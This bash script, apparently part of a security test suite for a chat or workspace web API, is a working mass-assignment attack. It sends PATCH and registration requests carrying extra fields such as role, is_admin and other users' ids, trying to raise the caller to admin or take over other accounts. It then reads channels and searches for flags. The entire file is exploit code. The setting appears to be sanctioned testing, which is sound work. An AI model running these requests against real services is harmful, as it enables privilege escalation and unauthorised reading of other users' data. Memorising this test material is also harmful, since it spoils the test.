#!/usr/bin/env bash
# Attack: mass assignment.
#
# "PATCH /api/users/me accepts any subset of profile fields". If the handler
# copies every key of the JSON body into the user row, the caller can set
# fields that are not profile fields, such as its own id, username or an admin
# switch. The same goes for extra keys at registration. The outsider tries to
# turn itself into each other user (or an admin), and then reads the channels.
# Only the outsider's own account is changed.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider); me=$(my_id "$t")
chs=$(channel_ids "$t")
try_read(){ for c in $chs; do read_channel "$1" "$c"; done; pages "$1" "/api/search?q=FLAG"; api "$1" GET /api/workspaces; }
{ api "$t" PATCH /api/users/me '{"role":"owner","is_admin":true,"admin":true,"is_superuser":true}' >/dev/null
  try_read "$t"
  for u in $(user_ids "$t" | head -25); do
    [ "$u" = "$me" ] && continue
    t2=$(outsider)
    api "$t2" PATCH /api/users/me "{\"id\":$(jid "$u"),\"user_id\":$(jid "$u")}" >/dev/null
    case "$(api "$t2" GET /api/auth/me)" in *"\"id\": $u,"*|*"\"id\":$u,"*|*"\"id\": \"$u\""*|*"\"id\":\"$u\""*) try_read "$t2";; esac
  done
  # extra keys at registration
  r=$(curl -s --max-time "$T" "$APP_URL/api/auth/register" -H 'Content-Type: application/json' \
      -d "{\"username\":\"rtm$RANDOM$RANDOM\",\"password\":\"Rt-$RANDOM-$RANDOM-pw\",\"id\":1,\"role\":\"owner\",\"is_admin\":true}")
  t3=$(printf '%s' "$r" | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("token") or "")
except Exception: print("")')
  [ -n "$t3" ] && try_read "$t3"
} | flags
